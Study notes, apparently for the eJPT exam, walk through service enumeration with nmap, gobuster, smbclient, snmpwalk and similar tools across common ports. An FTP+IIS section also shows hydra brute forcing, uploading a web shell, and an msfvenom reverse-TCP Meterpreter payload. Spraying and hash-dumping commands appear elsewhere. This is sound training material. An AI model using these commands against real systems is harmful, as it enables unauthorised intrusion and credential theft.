# 03a — Enumeration

Enumeration is the process of extracting as much information as possible from discovered services. The general pattern is always the same: **Nmap tells you what's open → you run the service-specific tool.**

> **Working inside msfconsole?** Every service below has Metasploit auxiliary scanner equivalents — see [[metasploit_enum]]. The commands here are the standalone-tool route; use whichever fits your workflow.

---

## Nmap

See [[nmap]] for full flag reference.

### Standard Workflow

```bash
# 0. Host discovery FIRST if given a network range (not a single IP)
nmap -sn <target>/24                     # ping sweep — find live hosts

# 1. Full port discovery — never skip, common-port scans miss a lot
nmap -p- -T4 <target>

# 2. Service + version detection on discovered ports only (faster than -p-)
nmap -sC -sV -p <open_ports> <target>

# 3. Aggressive scan — adds OS detection and extra scripts
nmap -A -p <open_ports> <target>

# 4. Save full output for exam reference
nmap -sC -sV -p- -oA full_scan <target>

# 5. UDP — only if TCP yields nothing interesting (slow)
nmap -sU --top-ports 100 <target>
# UDP ports worth noting: 53 DNS · 161 SNMP · 69 TFTP · 123 NTP · 2049 NFS
```

> **Tip:** `-T4` is the right balance of speed and reliability. `-T5` drops packets on slow networks.

### After Nmap — Find Known Exploits

Once you have service names and versions from `-sV`, check for public exploits before going further:

```bash
searchsploit <service> <version>        # e.g. searchsploit openssh 7.4
searchsploit -x <path/to/exploit>       # read exploit in terminal
searchsploit -m <path/to/exploit>       # copy exploit to current directory
```

---

## Web Enumeration (Port 80 / 443 / 8080 / 8443)

See [[web_enumeration]] for the full methodology — manual checks, OSINT, vhost/subdomain enumeration, and what to look for. See [[gobuster]] for full gobuster flag reference.

### Workflow

```bash
# 1. Manual quick wins — do before any tools
curl -I http://<target>                  # headers — leaks server, language, version
curl http://<target>/robots.txt          # disallowed paths
curl http://<target>/sitemap.xml         # full page map
whatweb http://<target>                  # tech stack fingerprint

# 2. Vulnerability sweep — run in background
nikto -h http://<target>

# 3. Directory and file brute force
# 3.1 default / unknown stack
gobuster dir -u http://<target> 
-w /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt 
-x php,html,txt,bak,zip,conf,config,old,sql,env,log 
-t 50

# 3.2 Linux / Apache / PHP
gobuster dir -u http://<target> 
-w /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt 
-x php,html,txt,bak,zip,conf,log,sql,env,old 
-t 50

# 3.3 Windows / IIS
gobuster dir -u http://<target> 
-w /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt 
-x asp,aspx,html,txt,bak,zip,config,old 
-t 50

# 3.3 Java / Tomcat
gobuster dir -u http://<target> 
-w /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt 
-x jsp,jspx,html,txt,bak,zip,xml,war 
-t 50

# 3.4 Maximum / stuck
gobuster dir -u http://<target> 
-w /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt 
-x php,html,txt,bak,zip,conf,config,old,sql,env,asp,aspx,jsp,xml,json,log,ini,cfg,py,rb 
-t 50

# 4. Recursive or deeper scan if needed
feroxbuster -u http://<target> \
  -w /usr/share/wordlists/SecLists/Discovery/Web-Content/raft-medium-directories.txt
```

---

## DNS (Port 53)

Zone transfers can dump every internal hostname — a quick win when misconfigured.

```bash
# Zone transfer attempt — dumps ALL DNS records if allowed
dig axfr @<target> <domain>
host -l <domain> <target>

# Automated DNS enumeration
dnsenum <domain>
dnsrecon -d <domain>

# Nmap
nmap -p 53 --script dns-zone-transfer --script-args dns-zone-transfer.domain=<domain> <target>
```

Look for: internal hostnames (mail, dev, admin, backup servers), which become new targets and hint at the network layout.

---

## File Services

### FTP (Port 21)

Anonymous login is extremely common in labs — always try it first.

```bash
ftp <target>
# Username: anonymous | Password: (blank or anonymous@domain.com)

# Download everything recursively without interactive shell
wget -r ftp://anonymous@<target>/

# Nmap scripts
nmap --script ftp-anon,ftp-brute -p 21 <target>
```

Look for: config files, SSH private keys, backup archives, writable directories.

> MSF: `auxiliary/scanner/ftp/*` — see [[metasploit_enum]]

### FTP + IIS — Upload Shell via FTP

When FTP and IIS run on the same host, a writable FTP directory that maps to the web root is a direct path from enumeration to code execution.

```bash
# Step 1 — confirm IIS is running alongside FTP
nmap -sV -p 21,80 <target>        # FTP on 21, IIS on 80

# Step 2 — log in (try anonymous first, brute if it fails)
ftp <target>
# Username: anonymous | Password: blank

# Brute force if anonymous fails
hydra -l admin -P /usr/share/wordlists/rockyou.txt ftp://<target>
# or MSF:
use auxiliary/scanner/ftp/ftp_login
set RHOSTS <target>
set USER_FILE users.txt
set PASS_FILE passwords.txt
run

# Step 3 — list directories, find one that maps to the web root
ls -la
# look for: wwwroot / inetpub / web / public_html / htdocs

# Step 4 — upload a shell
put shell.aspx          # IIS runs ASPX (Windows) — not PHP

# Step 5 — trigger via the web server
curl http://<target>/shell.aspx
# or browse to it directly in a browser
```

> **Key point — IIS = ASPX, not PHP.** IIS is a Windows web server that executes `.aspx`/`.asp`, not PHP. Generate the right payload:
> 
> ```bash
> msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<ip> LPORT=4444 -f aspx -o shell.aspx
> ```
> 
> Start a handler, upload via FTP to the web root, browse to the file, catch the session. If you're unsure which directory maps to the web root, check IIS defaults: `C:\inetpub\wwwroot\`.

### SMB (Port 445 / 139)

One of the highest-value services on Windows. Always try a null session first.

```bash
# List shares — no credentials (null session)
smbclient -L //<target> -N
smbmap -H <target>

# Connect to a share
smbclient //<target>/<share> -N
# Inside: ls / get <file> / put <file> / cd <dir> / recurse ON; prompt OFF; mget *

# All-in-one SMB + LDAP enumeration
enum4linux -a <target>
enum4linux-ng -A <target>              # improved rewrite, more detail

# Credential spraying / auth testing across hosts
crackmapexec smb <target> -u users.txt -p passwords.txt
crackmapexec smb <target> -u <user> -p <pass> --shares    # list shares with creds

# Nmap scripts
nmap --script smb-enum-shares,smb-enum-users -p 445 <target>
nmap --script smb-vuln-ms17-010 -p 445 <target>          # EternalBlue check — run this always

# manual share check
while read -r share; do
  smbclient "//<TARGET IP>/$share" -N -c "ls" &>/dev/null && echo "[+] Accessible: $share"
done < /root/Desktop/wordlists/shares.txt
```

Look for: readable shares with credentials or configs, writable shares for payload upload.

> MSF: `auxiliary/scanner/smb/*` (smb_version, smb_enumshares, smb_login, smb_ms17_010) — see [[metasploit_enum]]

### NFS (Port 111 / 2049)

```bash
# List exported shares
showmount -e <target>

# Mount a share locally
mkdir /tmp/nfs && mount -o rw <target>:/share /tmp/nfs

# Nmap
nmap --script nfs-showmount,nfs-ls,nfs-statfs -p 111,2049 <target>
```

Look for: readable shares with sensitive files, `no_root_squash` shares (privesc — see [[linux]]).

---

## RPC / NetBIOS (Port 111 / 135 / 137-139)

`rpcclient` null sessions can enumerate Windows users and groups without credentials — complements SMB.

```bash
# Null session RPC enumeration
rpcclient -U "" -N <target>
# Once connected:
#   enumdomusers      — list domain users
#   enumdomgroups     — list groups
#   querydominfo      — domain info
#   getdompwinfo      — password policy
#   queryuser <RID>   — detail on a specific user

# NetBIOS name scan
nbtscan <target>
nmblookup -A <target>
```

Look for: valid usernames (feed into Hydra/spraying), password policy (lockout thresholds before brute forcing).

> MSF: `auxiliary/scanner/dcerpc/*` — see [[metasploit_enum]]

---

## SSH (Port 22)

SSH itself is hard to attack directly — find credentials or keys through other services first.

```bash
nc <target> 22                                   # banner grab — reveals SSH version
nmap -sV -p 22 --script ssh-auth-methods <target>

# Connect with password
ssh <user>@<target>

# Connect with a private key (found on FTP, SMB, or web app)
chmod 600 id_rsa                                 # required — SSH rejects world-readable keys
ssh -i id_rsa <user>@<target>

ssh -p 2222 <user>@<target>                      # non-standard port
```

> MSF: `auxiliary/scanner/ssh/ssh_login` (brute force), `ssh_version` — see [[metasploit_enum]]

---

## Email Services (Port 25 / 110 / 143)

### SMTP (Port 25)

```bash
telnet <target> 25
# EHLO domain     — list supported features
# VRFY <user>     — check if a username exists → build a list for Hydra
# EXPN <list>     — expand mailing list to usernames

nmap -sV -p 25 --script smtp-commands,smtp-enum-users <target>
smtp-user-enum -M VRFY -U users.txt -t <target>
```

> MSF: `auxiliary/scanner/smtp/smtp_enum` — see [[metasploit_enum]]

### POP3 (Port 110)

```bash
telnet <target> 110
# USER <username>
# PASS <password>
# STAT / LIST / RETR <n> / QUIT
```

### IMAP (Port 143)

```bash
telnet <target> 143
# a1 LOGIN <user> <pass>
# a1 LIST "" "*"
# a1 SELECT INBOX
# a1 FETCH 1 BODY[]
# a1 LOGOUT
```

---

## SNMP (Port 161 / UDP)

Frequently overlooked because it's UDP (missed by default TCP scans). SNMP with a weak community string (`public` is the default) leaks a huge amount — usernames, running processes, installed software, network interfaces, open ports, sometimes credentials in process arguments.

```bash
# Brute force community strings first (public/private are most common)
onesixtyone -c /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt <target>

# Walk the entire MIB tree with a found community string
snmpwalk -v2c -c public <target>

# Targeted walks — specific useful OIDs
snmpwalk -v2c -c public <target> 1.3.6.1.4.1.77.1.2.25    # Windows users
snmpwalk -v2c -c public <target> 1.3.6.1.2.1.25.4.2.1.2   # running processes
snmpwalk -v2c -c public <target> 1.3.6.1.2.1.25.6.3.1.2   # installed software
snmpwalk -v2c -c public <target> 1.3.6.1.2.1.6.13.1.3     # TCP local ports
snmpwalk -v2c -c public <target> 1.3.6.1.2.1.25.4.2.1.4   # process paths/args

# Automated enumeration tool
snmp-check <target> -c public

# Nmap
nmap -sU -p 161 --script snmp-info,snmp-processes,snmp-win32-users <target>
```

Look for: usernames (for brute forcing), passwords passed as process arguments (`--stream-pass`, `-p password` style), software versions to search for exploits.

> MSF: `auxiliary/scanner/snmp/snmp_enum`, `snmp_login` — see [[metasploit_enum]]

---

## LDAP (Port 389 / 636)

Present in Active Directory environments — leaks users, groups, and domain structure.

```bash
# Anonymous bind — dump the directory
ldapsearch -x -H ldap://<target> -b "dc=domain,dc=com"
ldapsearch -x -H ldap://<target> -s base namingcontexts    # find the base DN first

# Nmap
nmap -p 389 --script ldap-search,ldap-rootdse <target>
```

Look for: usernames, group memberships, description fields (sometimes contain passwords), domain structure.

> MSF: `auxiliary/scanner/ldap/*` — see [[metasploit_enum]]

---

## Database Enumeration

Always try blank or default credentials first. Exposed databases often contain credentials or lead directly to code execution.

### MySQL (Port 3306)

```bash
mysql -u root -h <target>              # blank password
mysql -u root -h <target> -p           # try: root, password, toor, ''
nmap -sV -p 3306 --script mysql-info,mysql-databases,mysql-empty-password <target>
```

```sql
SHOW DATABASES;
USE <database>;
SHOW TABLES;
SELECT * FROM users;
SELECT user, password FROM mysql.user;  -- dump credential hashes
```

### MSSQL (Port 1433)

```bash
nmap -p 1433 --script ms-sql-info,ms-sql-config,ms-sql-empty-password <target>
mssqlclient.py <user>:<password>@<target>
mssqlclient.py <user>:<password>@<target> -windows-auth
```

### RDP (Port 3389)

```bash
# Is RDP open?
nmap -p 3389 <target>

# OS, hostname, domain leak
nmap -p 3389 --script rdp-ntlm-info <target>

# BlueKeep check (CVE-2019-0708) — Windows 7 / Server 2008 / XP / 2003
use auxiliary/scanner/rdp/cve_2019_0708_bluekeep
set RHOSTS <target>
run

# Connect with credentials
xfreerdp /u:<user> /p:<password> /v:<target>
rdesktop -u <user> -p <password> <target>
```

RDP isn't always on 3389 — if a full port scan shows an open port that nmap can't identify, test it:

```bash
use auxiliary/scanner/rdp/rdp_scanner
set RHOSTS <target>
set RPORT <odd_port>
run
```

### Redis (Port 6379)

```bash
redis-cli -h <target>
# info / keys * / get <key> / config get *
```

### MongoDB (Port 27017)

```bash
mongo <target>:27017
# show dbs / use <db> / show collections / db.<col>.find().pretty()
```

> MSF: `auxiliary/scanner/mysql/*`, `mssql/*`, `redis/*`, `mongodb/*` — see [[metasploit_enum]]

---

## Quick Reference — Port to Tool

|Port|Service|First Step|
|---|---|---|
|21|FTP|`ftp <target>` → anonymous login|
|22|SSH|Find creds/keys elsewhere; `ssh -i id_rsa <user>@<target>`|
|25|SMTP|`telnet <target> 25` → `VRFY <user>`|
|53|DNS|`dig axfr @<target> <domain>`|
|80/443/8080/8443|HTTP/HTTPS|`curl -I`, `nikto`, `gobuster dir`|
|110|POP3|`telnet <target> 110` → `USER / PASS`|
|111/2049|NFS|`showmount -e <target>`|
|135/139|RPC/NetBIOS|`rpcclient -U "" -N <target>`|
|139/445|SMB|`smbclient -L //<target> -N`|
|143|IMAP|`telnet <target> 143` → `LOGIN`|
|161 (UDP)|SNMP|`snmpwalk -v2c -c public <target>`|
|389/636|LDAP|`ldapsearch -x -H ldap://<target> -b "dc=..."`|
|1433|MSSQL|`nmap --script ms-sql-*` → `mssqlclient.py`|
|3306|MySQL|`mysql -u root -h <target>`|
|3389|RDP|`nmap --script rdp-ntlm-info` → `xfreerdp`|
|6379|Redis|`redis-cli -h <target>` → `keys *`|
|27017|MongoDB|`mongo <target>:27017` → `show dbs`|

---

## eJPT Tips

- **Full TCP port scan always** (`-p-`) — services hide on high/non-standard ports. Missing one loses you the box.
- **Don't forget UDP** — SNMP (161) and DNS (53) are UDP and missed by default TCP scans. A quick `-sU --top-ports 100` when stuck often reveals SNMP.
- **SNMP is the classic overlooked service** — `public` community string leaks usernames, processes, and passwords-in-process-args. Always check it.
- **Null sessions first on SMB and RPC** — `smbclient -L //<target> -N` and `rpcclient -U "" -N` cost nothing and often dump users/shares.
- **Anonymous FTP first** — before anything else on port 21, try `anonymous`.
- **FTP + IIS = ASPX shell** — if FTP and IIS coexist and you find a writable directory that maps to the web root, upload an ASPX payload (not PHP) and browse to it.
- **Enumerate usernames before brute forcing** — SMTP `VRFY`, `rpcclient enumdomusers`, SNMP user OIDs all build username lists. A short accurate list makes Hydra/ffuf practical.
- **searchsploit every version** — each service version from `-sV` is a potential CVE. Check before manual work.
- **Try found credentials everywhere** — a password from one service often works on SSH, SMB, and databases. Credential reuse is extremely common.
- **EternalBlue check on every Windows SMB target** — `nmap --script smb-vuln-ms17-010 -p 445 <target>` takes seconds and finds the most impactful Windows vuln.
- **Choose one tool per service** — either the standalone tool OR the Metasploit module, not both. Use `db_nmap` + MSF when you want everything stored and queryable (see [[metasploit_enum]]).

---

## Internal Services — Finding Hidden Listeners

Once you have a shell on a box, check what services are running locally that aren't exposed externally. Services bound to `127.0.0.1` are invisible from your Kali box and are frequently misconfigured or running with weak auth — they're the "assumed safe" services worth investigating.

```bash
# show all listening TCP and UDP ports with IP:port numbers and process info
netstat -tulpn

# if netstat isn't available (modern Linux often has ss instead)
ss -tulpn

# if neither works
cat /proc/net/tcp        # raw hex — harder to read but always present
```

### Reading the output

```
Proto  Local Address       Foreign Address  State   PID/Program
tcp    0.0.0.0:80          0.0.0.0:*        LISTEN  -     ← reachable from anywhere
tcp    127.0.0.1:8888      0.0.0.0:*        LISTEN  -     ← localhost ONLY ← investigate this
udp    127.0.0.11:38354    0.0.0.0:*                -     ← internal DNS resolver, ignore
```

Flag meanings:

- `-t` TCP, `-u` UDP, `-l` listening only, `-p` show PID/process, `-n` show raw numbers (no DNS resolution)
- **`127.0.0.1:<port>`** = only reachable from inside the box — the interesting find
- **`0.0.0.0:<port>`** = reachable from anywhere (already in your external scan)
- **PID shows `-`** = you don't have permission to see the owner (need root)

### What to do with a localhost-only port

```bash
# probe it — what is it?
nc 127.0.0.1 <port>               # raw TCP — type commands, see what responds
curl http://127.0.0.1:<port>/     # try as HTTP
curl http://127.0.0.1:<port>/ -d "password=<found_password>"

# reach it from Kali via a Meterpreter port forward
# (in meterpreter session)
portfwd add -l <port> -p <port> -r 127.0.0.1
# then from Kali: nc 127.0.0.1 <port> or curl http://127.0.0.1:<port>/
```

> **Why this matters:** a service on `127.0.0.1` was deliberately not exposed externally — the admin assumed "localhost = safe." It often has weaker auth, default credentials, or accepts a password found elsewhere on the box. In CTF/lab contexts, it's a common flag location — hit it with any passwords you've already found.